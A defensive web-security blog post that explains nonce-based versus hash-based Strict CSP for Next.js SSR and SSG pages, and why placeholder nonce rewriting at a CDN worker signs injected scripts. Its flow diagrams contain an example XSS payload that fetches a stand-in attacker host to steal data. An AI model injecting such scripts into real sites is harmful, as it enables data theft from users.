---
title: "CSP nonce vs hash: why SSR and SSG need different security architectures"
date: 2026-12-31
summary: The core difference between nonce-based and hash-based Strict CSP, why cached static pages break nonces, and the data flow trap behind naive Edge Worker placeholder replacement.
series: web-security
order: 203
part: Browser and frontend
draft: false
---

**What you'll learn:** the exact difference between a CSP nonce and a CSP hash, why SSR and SSG cannot safely share the same CSP mechanism, why replacing a static nonce placeholder in a CDN Worker can accidentally sign attacker code, and the industry-standard dual-track layout for Next.js.

When teams add [Strict CSP](/blog/strict-csp-vs-allowlists) to a Next.js app, they quickly hit a surprise: turning on per-request nonces forces *every page* to render dynamically (SSR), which disables static generation (SSG) and prevents CDN edge caching of HTML.

Understanding why requires looking at what a **nonce** and a **hash** actually verify.

## The key difference in one table

| Dimension | Nonce-based Strict CSP | Hash-based Strict CSP |
| --- | --- | --- |
| What the browser checks | The **label** on `<script nonce="...">` matches a fresh random token in the header | The **content** inside `<script>...</script>` hashes (SHA-256) to a fingerprint in the header |
| Can the HTML be cached by a CDN? | **No.** Reusing a nonce destroys its security | **Yes.** The script content and hash are fixed at build time |
| Can inline script data vary per user? | **Yes.** As long as the server attaches this request's nonce | **No.** Changing a single byte invalidates the SHA-256 hash |
| Best fit | Dynamic SSR app pages (`/brands/*`, `/account/*`) | Static SSG / CDN-cached public pages (`/`, `/guides/*`, `/about`) |

## Flow 1: SSR + per-request nonce (safe)

In a dynamic SSR request, the attacker prepares their payload *before* the request happens, while the server generates the nonce *during* the request inside trusted code:

```text
[Attacker payload stored earlier]
  <script>fetch("https://evil.example/steal")</script>
  (Attacker cannot predict the random nonce generated later)

        │
        ▼
[1] Request arrives at server middleware (e.g. proxy.ts)
    ├─ Generate 128-bit random nonce = "R9k2xP7q=="
    ├─ Overwrite incoming x-nonce header (prevents header spoofing)
    └─ Set response header:
       Content-Security-Policy: script-src 'nonce-R9k2xP7q==' 'strict-dynamic'

        │
        ▼
[2] Next.js SSR renders HTML
    ├─ Framework scripts get the server nonce:
    │    <script nonce="R9k2xP7q==" src="/_next/static/main.js"></script>
    └─ Untrusted HTML injected by a bug has NO matching nonce:
         <script>fetch("https://evil.example/steal")</script>

        │
        ▼
[3] Browser verifies
    ├─ Nonce matches "R9k2xP7q=="  ──▶ runs
    └─ Missing or wrong nonce      ──▶ blocked
```

The attacker never has access to the server's in-memory `nonce` variable, so they cannot stamp their own script tag.

## Flow 2: The Edge Worker placeholder trap (unsafe if any injection exists)

It is tempting to keep SSG fast by outputting a fixed placeholder like `nonce="__NONCE__"` at build time, caching the HTML on a CDN, and letting an Edge Worker swap `__NONCE__` for a random nonce on every request.

Look at what happens if an XSS bug ever sneaks into that HTML:

```text
[Origin / CDN cached HTML contains an injected script]
  <script nonce="__NONCE__" src="/_next/static/main.js"></script>
  <script nonce="__NONCE__">fetch("https://evil.example/steal")</script>

        │
        ▼
[Edge Worker runs HTMLRewriter]
  ├─ Generates random nonce = "Z8m1vQ3w=="
  └─ Cannot tell which <script> came from Next.js vs an attacker,
     so it replaces BOTH placeholders:
     <script nonce="Z8m1vQ3w==" src="/_next/static/main.js"></script>
     <script nonce="Z8m1vQ3w==">fetch("https://evil.example/steal")</script>  <-- SIGNED!

        │
        ▼
[Browser verifies] Both match "Z8m1vQ3w=="  ──▶ XSS SUCCEEDS
```

> [!WARNING] Why placeholder rewriting fails
> A post-cache Worker that replaces a known placeholder (or blindly stamps every `<script>` tag) turns the CDN into a signing oracle for attackers. If the page can ever contain dynamic or external input, do not use this pattern.

## Flow 3: SSG + hash-based Strict CSP (industry standard)

For static pages cached at the CDN edge, use a SHA-256 hash of each legitimate inline script instead of a nonce:

```text
[Build time — no user requests, no untrusted runtime input]
  1. Static HTML includes: <script>window.__BOOT__=1;</script>
  2. Build computes: sha256("window.__BOOT__=1;") = "a7f3...k9Q="
  3. CDN serves the cached HTML with a fixed header:
     Content-Security-Policy: script-src 'sha256-a7f3...k9Q=' 'strict-dynamic'

[Runtime in browser]
  1. Legitimate script hashes to "a7f3...k9Q="  ──▶ runs (and loads bundles via strict-dynamic)
  2. Injected script hashes to something else   ──▶ blocked
```

Even though the header hash is public, an attacker cannot create a different script that produces the same SHA-256 digest.

## Putting both together in one architecture

In a Next.js app that wants both fast CDN-cached marketing pages and strict protection for logged-in routes, split rendering into two tracks:

- **Public static track (SSG / CDN Edge Cache):** anonymous HTML only (no `getSession()`, no cookie-based locale — put locale in the URL like `/en/` and `/zh-TW/` for both cache keys and SEO `hreflang`), served with **Hash-based Strict CSP** and `Cache-Control: public, s-maxage=...`.
- **Authenticated app track (SSR / Cache Bypass):** dynamic HTML per request, served with **Nonce-based Strict CSP** and `Cache-Control: private, no-store`.

Larger SaaS teams often take this one step further and deploy the marketing site and the application on separate subdomains (`example.com` vs `app.example.com`) so session cookies and CSP headers never even share a route tree.

> [!PRINCIPLE] Core principle
> Use nonce-based Strict CSP for dynamic SSR pages and hash-based Strict CSP for static, CDN-cached pages. Never cache a nonce, and never let an edge script blindly stamp nonces onto HTML.
